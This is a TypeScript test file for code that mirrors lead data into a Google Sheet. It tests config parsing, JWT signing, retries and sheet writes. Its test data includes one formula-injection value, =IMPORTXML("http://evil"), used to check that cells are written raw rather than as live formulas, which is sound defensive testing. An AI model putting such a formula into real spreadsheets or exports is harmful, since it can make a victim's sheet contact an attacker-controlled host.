import { createVerify, generateKeyPairSync } from "node:crypto";
import { describe, expect, it, vi } from "vitest";
import { fetchWithRetry } from "@/lib/http/retry";
import { normalizePrivateKey, parseSpreadsheetId, sheetsConfigFromEnv } from "./config";
import { a1, columnName, explainGoogleError, mirrorToSheet, SheetsClient, signServiceAccountJwt } from "./google";
import { sheetsStatus, sheetsTone } from "./status";

const { privateKey, publicKey } = generateKeyPairSync("rsa", { modulusLength: 2048 });
const PEM = privateKey.export({ type: "pkcs8", format: "pem" }).toString();
const SHEET_ID = "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";

const config = { clientEmail: "mirror@proj.iam.gserviceaccount.com", privateKey: PEM, spreadsheetId: SHEET_ID, tab: "Leads" };

describe("config", () => {
  it("reads the sheet id from an id or a URL", () => {
    expect(parseSpreadsheetId(SHEET_ID)).toBe(SHEET_ID);
    expect(parseSpreadsheetId(`https://docs.google.com/spreadsheets/d/${SHEET_ID}/edit#gid=0`)).toBe(SHEET_ID);
    expect(parseSpreadsheetId("not a sheet")).toBeNull();
    expect(parseSpreadsheetId(undefined)).toBeNull();
  });

  it("fixes private keys pasted with literal \\n and quotes", () => {
    expect(normalizePrivateKey('"-----BEGIN PRIVATE KEY-----\\nabc\\n-----END PRIVATE KEY-----\\n"')).toBe("-----BEGIN PRIVATE KEY-----\nabc\n-----END PRIVATE KEY-----\n");
  });

  it("is off with no settings and explains a half-done setup", () => {
    expect(sheetsConfigFromEnv({})).toEqual({ config: null, problem: null });
    expect(sheetsConfigFromEnv({ GOOGLE_SHEET_ID: SHEET_ID }).problem).toMatch(/GOOGLE_SERVICE_ACCOUNT_EMAIL/);
    expect(sheetsConfigFromEnv({ GOOGLE_SHEET_ID: SHEET_ID, GOOGLE_SERVICE_ACCOUNT_EMAIL: config.clientEmail, GOOGLE_PRIVATE_KEY: "nope" }).problem).toMatch(/BEGIN PRIVATE KEY/);
    expect(sheetsConfigFromEnv({ GOOGLE_SERVICE_ACCOUNT_JSON: "{not json" }).problem).toMatch(/valid service account/);
  });

  it("accepts the whole key file or the email and key", () => {
    const fromJson = sheetsConfigFromEnv({
      GOOGLE_SERVICE_ACCOUNT_JSON: JSON.stringify({ type: "service_account", client_email: config.clientEmail, private_key: PEM }),
      GOOGLE_SHEET_ID: `https://docs.google.com/spreadsheets/d/${SHEET_ID}/edit`,
    });
    expect(fromJson.config).toMatchObject({ clientEmail: config.clientEmail, spreadsheetId: SHEET_ID, tab: "Leads" });
    const fromParts = sheetsConfigFromEnv({
      GOOGLE_SERVICE_ACCOUNT_EMAIL: config.clientEmail,
      GOOGLE_PRIVATE_KEY: PEM.replace(/\n/g, "\\n"),
      GOOGLE_SHEET_ID: SHEET_ID,
      GOOGLE_SHEET_TAB: "Portal leads",
    });
    expect(fromParts.config?.privateKey).toBe(PEM);
    expect(fromParts.config?.tab).toBe("Portal leads");
  });
});

describe("service account JWT", () => {
  it("is signed with RS256 for the Sheets scope", () => {
    const jwt = signServiceAccountJwt(config, 1_700_000_000);
    const [header, claims, signature] = jwt.split(".");
    expect(JSON.parse(Buffer.from(header, "base64url").toString())).toEqual({ alg: "RS256", typ: "JWT" });
    expect(JSON.parse(Buffer.from(claims, "base64url").toString())).toEqual({
      iss: config.clientEmail,
      scope: "https://www.googleapis.com/auth/spreadsheets",
      aud: "https://oauth2.googleapis.com/token",
      iat: 1_700_000_000,
      exp: 1_700_003_600,
    });
    const verifier = createVerify("RSA-SHA256");
    verifier.update(`${header}.${claims}`);
    expect(verifier.verify(publicKey, Buffer.from(signature, "base64url"))).toBe(true);
  });
});

describe("errors and helpers", () => {
  it("explains Google's errors in plain words", () => {
    expect(explainGoogleError(403, JSON.stringify({ error: { message: "The caller does not have permission" } }))).toMatch(/Share the sheet/);
    expect(explainGoogleError(404, "{}")).toMatch(/GOOGLE_SHEET_ID/);
    expect(explainGoogleError(400, JSON.stringify({ error: "invalid_grant", error_description: "Invalid JWT Signature." }))).toMatch(/key/);
    expect(explainGoogleError(403, JSON.stringify({ error: { message: "Google Sheets API has not been used in project 1 before or it is disabled" } }))).toMatch(/(Turn on|Share)/);
  });

  it("quotes tab names and names columns", () => {
    expect(a1("Leads", "A1")).toBe("'Leads'!A1");
    expect(a1("Bob's leads", "A1")).toBe("'Bob''s leads'!A1");
    expect(columnName(30)).toBe("AE");
  });

  it("status colors", () => {
    const base = sheetsStatus({}, {});
    expect(sheetsTone(base)).toBe("off");
    const env = { GOOGLE_SERVICE_ACCOUNT_EMAIL: config.clientEmail, GOOGLE_PRIVATE_KEY: PEM, GOOGLE_SHEET_ID: SHEET_ID };
    expect(sheetsTone(sheetsStatus({}, env))).toBe("waiting");
    expect(sheetsTone(sheetsStatus({ last_attempt_at: "2026-12-10T10:00:00Z", last_success_at: "2026-12-10T10:00:00Z", rows: 3 }, env))).toBe("ok");
    expect(sheetsTone(sheetsStatus({ last_attempt_at: "2026-12-10T11:00:00Z", last_success_at: "2026-12-10T10:00:00Z", error: "boom" }, env))).toBe("error");
    expect(sheetsStatus({}, env).sheetUrl).toBe(`https://docs.google.com/spreadsheets/d/${SHEET_ID}/edit`);
  });
});

describe("fetchWithRetry", () => {
  it("retries 503s and network errors, then returns", async () => {
    const fetchMock = vi
      .fn()
      .mockRejectedValueOnce(new TypeError("fetch failed"))
      .mockResolvedValueOnce(new Response("busy", { status: 503 }))
      .mockResolvedValueOnce(new Response("ok", { status: 200 }));
    const res = await fetchWithRetry("https://example.test", {}, { fetch: fetchMock, sleep: async () => {} });
    expect(res.status).toBe(200);
    expect(fetchMock).toHaveBeenCalledTimes(3);
  });

  it("does not retry a 400", async () => {
    const fetchMock = vi.fn().mockResolvedValue(new Response("bad", { status: 400 }));
    const res = await fetchWithRetry("https://example.test", {}, { fetch: fetchMock, sleep: async () => {} });
    expect(res.status).toBe(400);
    expect(fetchMock).toHaveBeenCalledTimes(1);
  });
});

type Call = { url: string; method: string; body: unknown };

function fakeGoogle(tab: { sheetId: number; title: string; rowCount: number; columnCount: number } | null) {
  const calls: Call[] = [];
  const fetchMock = vi.fn(async (url: string, init?: RequestInit) => {
    const body = init?.body ? (typeof init.body === "string" && init.body.startsWith("{") ? JSON.parse(init.body) : String(init.body)) : undefined;
    calls.push({ url, method: init?.method ?? "GET", body });
    if (url.startsWith("https://oauth2.googleapis.com/token")) return Response.json({ access_token: "tok", expires_in: 3600 });
    if (url.includes("?fields=sheets")) {
      return Response.json({ sheets: tab ? [{ properties: { sheetId: tab.sheetId, title: tab.title, gridProperties: { rowCount: tab.rowCount, columnCount: tab.columnCount } } }] : [] });
    }
    if (url.endsWith(":batchUpdate")) {
      const requests = (body as { requests: { addSheet?: unknown }[] }).requests;
      return Response.json({ replies: requests.map((r) => (r.addSheet ? { addSheet: { properties: { sheetId: 777 } } } : {})) });
    }
    return Response.json({});
  });
  return { calls, fetchMock };
}

describe("mirrorToSheet", () => {
  const values = [
    ["Company", "Score"],
    ["=IMPORTXML(\"http://evil\")", 80],
    ["Acme", 60],
  ];

  it("creates the tab, styles the header and writes values as RAW", async () => {
    const { calls, fetchMock } = fakeGoogle(null);
    const client = new SheetsClient({ ...config, clientEmail: "create@proj.iam.gserviceaccount.com" }, fetchMock, () => 1_700_000_000_000);
    const { sheetId } = await mirrorToSheet(client, "Leads", values);
    expect(sheetId).toBe(777);
    const add = calls.find((c) => c.url.endsWith(":batchUpdate") && JSON.stringify(c.body).includes("addSheet"));
    expect(add).toBeTruthy();
    const write = calls.find((c) => c.method === "PUT")!;
    expect(write.url).toContain("valueInputOption=RAW");
    expect(decodeURIComponent(write.url)).toContain("'Leads'!A1");
    expect((write.body as { values: unknown[][] }).values).toEqual(values);
    expect(calls.some((c) => c.url.includes(":clear"))).toBe(false);
    expect(calls.every((c) => c.url.startsWith("https://oauth2.googleapis.com") || c.url.includes(SHEET_ID))).toBe(true);
  });

  it("clears rows left over from a longer sheet and reuses the access token", async () => {
    const { calls, fetchMock } = fakeGoogle({ sheetId: 5, title: "Leads", rowCount: 40, columnCount: 2 });
    const client = new SheetsClient({ ...config, clientEmail: "reuse@proj.iam.gserviceaccount.com" }, fetchMock, () => 1_700_000_000_000);
    await mirrorToSheet(client, "Leads", values);
    await mirrorToSheet(client, "Leads", values);
    const clear = calls.filter((c) => c.url.includes(":clear"));
    expect(clear).toHaveLength(2);
    expect(decodeURIComponent(clear[0].url)).toContain("'Leads'!A4:B40");
    expect(calls.filter((c) => c.url.startsWith("https://oauth2.googleapis.com/token"))).toHaveLength(1);
    const auth = fetchMock.mock.calls.find(([url]) => String(url).includes("sheets.googleapis.com"))?.[1] as RequestInit;
    expect((auth.headers as Record<string, string>).Authorization).toBe("Bearer tok");
  });

  it("turns a permission error into a clear message", async () => {
    const fetchMock = vi.fn(async (url: string) => {
      if (url.startsWith("https://oauth2.googleapis.com/token")) return Response.json({ access_token: "tok", expires_in: 3600 });
      return Response.json({ error: { code: 403, message: "The caller does not have permission", status: "PERMISSION_DENIED" } }, { status: 403 });
    });
    const client = new SheetsClient({ ...config, clientEmail: "denied@proj.iam.gserviceaccount.com" }, fetchMock);
    await expect(mirrorToSheet(client, "Leads", values)).rejects.toThrow(/Share the sheet with the service account/);
  });
});
